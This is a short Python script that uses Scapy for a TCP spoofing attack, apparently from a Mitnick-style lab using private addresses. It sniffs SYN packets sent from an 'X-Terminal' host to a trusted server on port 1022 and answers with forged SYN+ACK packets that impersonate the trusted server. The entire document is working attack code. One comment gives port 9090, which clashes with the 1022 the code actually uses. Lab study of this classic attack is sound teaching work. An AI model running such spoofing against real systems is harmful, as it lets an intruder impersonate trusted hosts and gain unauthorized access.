#!/usr/bin/python3
from scapy.all import *

# Network roles
x_ip = "10.0.2.5"       # X-Terminal (source of SYN)
srv_ip = "10.0.2.6"     # Trusted server IP (spoofed destination)
back_conn_port = 1022   # Port attacker is pretending to listen on

def spoof_second_conn(pkt):
    if pkt.haslayer(TCP) and pkt[TCP].flags == 'S':
        print(f"[+] Caught SYN to port {back_conn_port} from {pkt[IP].src}")

        # Extract fields from SYN
        client_seq = pkt[TCP].seq
        client_ip = pkt[IP].src
        client_port = pkt[TCP].sport

        # Craft SYN+ACK response
        ip = IP(src=srv_ip, dst=client_ip)
        tcp = TCP(
            sport=back_conn_port,
            dport=client_port,
            flags='SA',
            seq=2000,               # Can be any number
            ack=client_seq + 1
        )

        send(ip/tcp, verbose=1)
        print("[+] Sent SYN+ACK in response to second connection.")

# Precise BPF filter:
# - Only SYN packets (no ACK bit set)
# - From X-Terminal to Trusted Server
# - To port 9090
filter_str = (
    f"tcp and src host {x_ip} and dst host {srv_ip} "
    f"and dst port {back_conn_port} "
    f"and tcp[tcpflags] & tcp-syn != 0 "
    f"and tcp[tcpflags] & tcp-ack == 0"
)

# Start sniffing
sniff(filter=filter_str, prn=spoof_second_conn, iface="enp0s3", store=0)

